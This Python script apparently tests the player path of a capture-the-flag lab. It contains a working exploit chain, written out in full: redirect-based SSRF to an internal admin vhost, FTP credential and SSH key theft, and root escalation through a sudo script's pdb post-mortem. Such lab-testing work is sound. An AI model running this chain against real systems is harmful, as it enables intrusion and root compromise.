#!/usr/bin/env python3
"""Network-only Forge acceptance: SSRF Flag -> FTP Flag/key -> SSH Flag -> root PDB Flag."""
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlsplit, parse_qs, urlencode
from threading import Thread
from io import StringIO
import os
import re
import time
import requests
import paramiko

TARGET = os.environ.get("TARGET_URL", "http://forge-target").rstrip("/")
EXPECTED_SSRF = os.environ["EXPECTED_SSRF_FLAG"]
EXPECTED_FTP = os.environ["EXPECTED_FTP_FLAG"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]
MODE = os.environ.get("CHALLENGE_MODE", "integrated")
if MODE not in {"ssrf", "ftp", "ssh", "privesc", "integrated"}:
    raise SystemExit("CHALLENGE_MODE must be ssrf, ftp, ssh, privesc or integrated")
CALLBACK_PORT = 9000
REDIRECT_USER = None
REDIRECT_PASS = None

class Redirector(BaseHTTPRequestHandler):
    def do_GET(self):
        path = urlsplit(self.path)
        if path.path == "/announcements":
            location = "http://admin.forge.test/announcements"
        elif path.path in {"/ftp", "/ftps", "/key"}:
            query = parse_qs(path.query)
            default_file = "backup/ssh_key" if path.path == "/key" else "ftp.txt"
            filename = query.get("file", [default_file])[0]
            scheme = "ftps" if path.path == "/ftps" else "ftp"
            ftp_url = f"{scheme}://{REDIRECT_USER}:{REDIRECT_PASS}@127.0.0.1/{filename}"
            location = "http://admin.forge.test/upload?" + urlencode({"u": ftp_url})
        else:
            self.send_error(404)
            return
        self.send_response(302)
        self.send_header("Location", location)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def log_message(self, *_args):
        pass

def start_redirector():
    server = ThreadingHTTPServer(("0.0.0.0", CALLBACK_PORT), Redirector)
    Thread(target=server.serve_forever, daemon=True).start()
    return server

def public_upload(url):
    response = requests.post(TARGET + "/upload", data={"url": url, "remote": "1"}, timeout=20)
    assert response.status_code == 200, response.text[:800]
    match = re.search(r'href="(/uploads/[^"]+)"', response.text)
    assert match, "upload response did not contain a stored result URL"
    result = requests.get(TARGET + match.group(1), timeout=15)
    result.raise_for_status()
    return result.content.decode("utf-8", "replace")

def recv_until(channel, needle, timeout=12):
    end = time.monotonic() + timeout
    data = b""
    while time.monotonic() < end:
        if channel.recv_ready():
            data += channel.recv(65535)
            if needle in data:
                return data
        elif channel.exit_status_ready():
            raise RuntimeError("SSH process exited before expected prompt: " + data.decode("utf-8", "replace"))
        time.sleep(0.05)
    raise TimeoutError("did not receive " + repr(needle) + ": " + data.decode("utf-8", "replace"))

def main():
    global REDIRECT_USER, REDIRECT_PASS
    server = start_redirector()
    try:
        home = requests.get(TARGET + "/", timeout=10)
        assert home.status_code == 200 and "Forge Gallery" in home.text
        upload_page = requests.get(TARGET + "/upload", timeout=10)
        assert upload_page.status_code == 200 and "Upload from URL" in upload_page.text
        direct_admin = requests.get(TARGET + "/announcements", headers={"Host": "admin.forge.test"}, timeout=10)
        assert direct_admin.status_code == 403, f"admin vhost should reject non-loopback clients, got {direct_admin.status_code}"
        blocked = requests.post(TARGET + "/upload", data={"url": "http://localhost/", "remote": "1"}, timeout=10)
        assert blocked.status_code == 400 and "blacklisted" in blocked.text.lower()
        print("PASS: public gallery, local/remote upload modes, direct admin denial and URL blacklist", flush=True)

        # Normal image uploads must feed the actual gallery, rather than
        # returning an opaque download link without a visible picture.
        import base64
        tiny_png = base64.b64decode(
            "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVQIHWP4z8DwHwAFgAI/ScL/nQAAAABJRU5ErkJggg=="
        )
        photo = requests.post(TARGET + "/upload", files={
            "file": ("photo.png", tiny_png, "image/png")
        }, timeout=12)
        assert photo.status_code == 200 and "Uploaded picture preview" in photo.text
        result_link = re.search(r'href="(/uploads/[^"]+)" class="uploaded-preview"', photo.text)
        assert result_link, "Upload preview did not reference a real stored image"
        gallery_image = result_link.group(1)
        picture = requests.get(TARGET + gallery_image, timeout=10)
        assert picture.status_code == 200 and picture.content == tiny_png
        assert picture.headers.get("Content-Type", "").startswith("image/png")
        gallery = requests.get(TARGET + "/", timeout=10)
        assert gallery.status_code == 200 and gallery_image in gallery.text
        assert "gallery-grid" in gallery.text, "Gallery failed to show the uploaded picture"
        print("PASS: real local image upload, MIME type, preview and shared gallery", flush=True)

        announcements = public_upload(f"http://forge-player:{CALLBACK_PORT}/announcements")
        assert "Admin Portal" in announcements or "Announcements" in announcements
        ssrf_flag = re.search(r"TTP\{[a-z2-7]{16}\}", announcements)
        assert ssrf_flag and ssrf_flag.group(0) == EXPECTED_SSRF, "first-stage internal announcement Flag mismatch"
        public_gallery = requests.get(TARGET + "/", timeout=10)
        assert EXPECTED_SSRF not in public_gallery.text, "Text-only internal file was exposed in image gallery"
        credential = re.search(r"user:([A-Za-z0-9!@#$%^&*_-]+)", announcements)
        assert credential, "internal announcements did not disclose FTP credentials"
        REDIRECT_USER, REDIRECT_PASS = "user", credential.group(1)
        print("PASS: real redirect SSRF reaches localhost-only admin vhost and retrieves first-stage Flag", flush=True)
        if MODE == "ssrf":
            print("Forge SSRF Challenge: PASS", flush=True)
            return

        ftp_flag = public_upload(f"http://forge-player:{CALLBACK_PORT}/ftp?file=ftp.txt").strip()
        assert ftp_flag == EXPECTED_FTP, f"FTP stage Flag mismatch: {ftp_flag!r}"
        ftps_flag = public_upload(f"http://forge-player:{CALLBACK_PORT}/ftps?file=ftp.txt").strip()
        assert ftps_flag == EXPECTED_FTP, f"explicit FTPS retrieval mismatch: {ftps_flag!r}"
        print("PASS: real FTP and explicit FTPS retrieval both work", flush=True)
        if MODE == "ftp":
            print("Forge FTP Challenge: PASS", flush=True)
            return
        private_key = public_upload(f"http://forge-player:{CALLBACK_PORT}/key?file=backup%2Fssh_key")
        assert "BEGIN OPENSSH PRIVATE KEY" in private_key
        print("PASS: real urllib FTP handler retrieves second-stage Flag and SSH key backup", flush=True)

        key = paramiko.Ed25519Key.from_private_key(StringIO(private_key))
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect("forge-target", username="user", pkey=key, timeout=10, allow_agent=False, look_for_keys=False)
        _stdin, stdout, _stderr = ssh.exec_command("cat /home/user/user.txt", timeout=10)
        ssh_user_flag = stdout.read().decode().strip()
        assert ssh_user_flag == EXPECTED_USER, f"SSH foothold Flag mismatch: {ssh_user_flag!r}"
        _stdin, stdout, _stderr = ssh.exec_command("cat /root/root.txt 2>/dev/null; test -r /opt/forge/flags/root.txt", timeout=10)
        assert stdout.channel.recv_exit_status() != 0, "ordinary SSH user can read the Root Flag through an unintended path"
        print("PASS: recovered key authenticates to real OpenSSH user; Root Flag remains unreadable", flush=True)
        if MODE == "ssh":
            print("Forge SSH Challenge: PASS", flush=True)
            return

        channel = ssh.get_transport().open_session()
        channel.get_pty()
        channel.exec_command("sudo -n /usr/bin/python3 /opt/remote-manage.py")
        startup = recv_until(channel, b"Listening on localhost:")
        match = re.search(rb"Listening on localhost:(\d+)", startup)
        assert match, startup.decode("utf-8", "replace")
        port = int(match.group(1))
        tunnel = ssh.get_transport().open_channel("direct-tcpip", ("127.0.0.1", port), ("127.0.0.1", 0))
        tunnel.sendall(b"secretadminpassword\n")
        time.sleep(0.2)
        tunnel.sendall(b"not-an-integer\n")
        pdb_prompt = recv_until(channel, b"(Pdb)")
        assert b"invalid literal" in pdb_prompt or b"ValueError" in pdb_prompt
        channel.send("!print(open('/root/root.txt').read())\n")
        root_output = recv_until(channel, b"(Pdb)")
        text = root_output.decode("utf-8", "replace")
        found = re.search(r"TTP\{[a-z2-7]{16}\}", text)
        assert found and found.group(0) == EXPECTED_ROOT, "root PDB did not reveal the exact Root Flag"
        print("PASS: sudo remote-manage exception enters real root pdb.post_mortem and reveals fourth Flag", flush=True)
        print("Forge " + MODE + " Challenge player path: PASS", flush=True)
        tunnel.close()
        channel.close()
        ssh.close()
    finally:
        server.shutdown()
        server.server_close()

if __name__ == "__main__":
    main()
